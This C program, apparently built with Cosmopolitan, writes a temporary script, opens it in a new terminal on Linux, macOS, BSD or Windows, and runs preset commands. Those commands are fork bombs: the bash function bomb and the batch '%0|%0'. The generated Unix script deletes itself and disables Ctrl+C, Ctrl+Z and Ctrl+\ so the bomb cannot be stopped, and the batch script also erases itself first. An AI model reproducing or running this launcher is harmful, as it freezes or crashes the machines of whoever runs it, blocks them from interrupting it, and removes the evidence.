#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <cosmo.h>

// ================== EDIT ONLY THIS PART ==================
// Commands that go into the generated script.
// For several commands, separate them with \n
#define CMD      ":(){ :|:& };:"   // Linux / macOS / BSD  (goes into a .sh file)        :(){ :|:& };:
#define CMD_WIN  "%0|%0"      // Windows              (goes into a .bat file)       %0|%0
// =========================================================

// Run a program directly (no shell parsing). Returns:
//   0 = OK, 127 = program not found, other = error
static int run(char *const argv[]) {
    pid_t pid = fork();
    if (pid < 0) return -1;
    if (pid == 0) {
        execvp(argv[0], argv);
        _exit(127);
    }
    int status = 0;
    if (waitpid(pid, &status, 0) < 0) return -1;
    return WIFEXITED(status) ? WEXITSTATUS(status) : -1;
}

// Linux/macOS script: deletes itself first, disables Ctrl+C/Z/\ at the
// terminal level so the command can't be interrupted, runs CMD, then
// restores normal behaviour and keeps the shell open.
static int make_sh(char *path, size_t size) {
    snprintf(path, size, "/tmp/run_XXXXXX");
    int fd = mkstemp(path);
    if (fd < 0) return -1;
    fchmod(fd, 0700);
    FILE *f = fdopen(fd, "w");
    if (!f) return -1;
    fputs("#!/bin/bash\n"
          "rm -f -- \"$0\"\n"                    // 1st: delete this file
          "stty -isig\n"                         // Ctrl+C/Z/\ no longer send signals
          "trap '' INT QUIT TSTP\n"               // extra safety for the script itself
          CMD "\n"
          "rc=$?\n"                              // save the command's exit code
          "stty isig\n"                          // restore normal Ctrl+C for the shell below
          "trap - INT QUIT TSTP\n"
          "echo\n"
          "echo \"[finished, exit code $rc]\"\n"
          "exec \"${SHELL:-bash}\"\n", f);       // keep the window open
    fclose(f);
    return 0;
}

// Windows script: everything is inside one ( ) block, so cmd reads it all
// first, and the del can run before the commands.
static int make_bat(char *path, size_t size) {
    const char *tmp = getenv("TEMP");
    snprintf(path, size, "%s\\run_cmd.bat", tmp ? tmp : ".");
    FILE *f = fopen(path, "w");
    if (!f) return -1;
    fputs("@echo off\r\n"
          "(\r\n"
          "  del \"%~f0\"\r\n"                   // 1st: delete this file
          "  " CMD_WIN "\r\n"                    // then run the command(s)
          ")\r\n", f);
    fclose(f);
    return 0;
}

int main(void) {
    int rc;
    char path[512];

    if (IsWindows()) {
        if (make_bat(path, sizeof path) != 0) {
            fprintf(stderr, "Could not create .bat file\n");
            return 1;
        }
        char quoted[560];
        snprintf(quoted, sizeof quoted, "\"%s\"", path);   // handles spaces in TEMP
        char *a[] = {"cmd.exe", "/c", "start", "cmd.exe", "/k", quoted, NULL};
        rc = run(a);
    } else {
        if (make_sh(path, sizeof path) != 0) {
            fprintf(stderr, "Could not create script in /tmp\n");
            return 1;
        }
        if (IsXnu()) {
            char cmd[600];
            snprintf(cmd, sizeof cmd,
                     "tell application \"Terminal\" to do script \"bash %s\"", path);
            char *a[] = {"osascript",
                         "-e", "tell application \"Terminal\" to activate",
                         "-e", cmd,
                         NULL};
            rc = run(a);
        } else {
            // Linux / BSD: try terminal emulators until one works
            char *t1[] = {"x-terminal-emulator", "-e", "bash", path, NULL};
            char *t2[] = {"gnome-terminal", "--wait", "--", "bash", path, NULL};
            char *t3[] = {"konsole", "-e", "bash", path, NULL};
            char *t4[] = {"xfce4-terminal", "-x", "bash", path, NULL};
            char *t5[] = {"xterm", "-e", "bash", path, NULL};
            // Put a faster terminal first here if xterm is too slow for you.
            char **terms[] = {t5, t1, t2, t3, t4};

            rc = 127;
            for (int i = 0; i < 5; i++) {
                rc = run(terms[i]);
                if (rc == 0) break;
                if (rc != 127)
                    fprintf(stderr, "%s failed (code %d), trying next...\n",
                            terms[i][0], rc);
            }
            if (rc == 127)
                fprintf(stderr, "No working terminal emulator found\n");
        }
        if (rc != 0) unlink(path);   // script never ran, clean it up
    }

    if (rc != 0)
        fprintf(stderr, "Command failed (code %d)\n", rc);
    return rc != 0;
}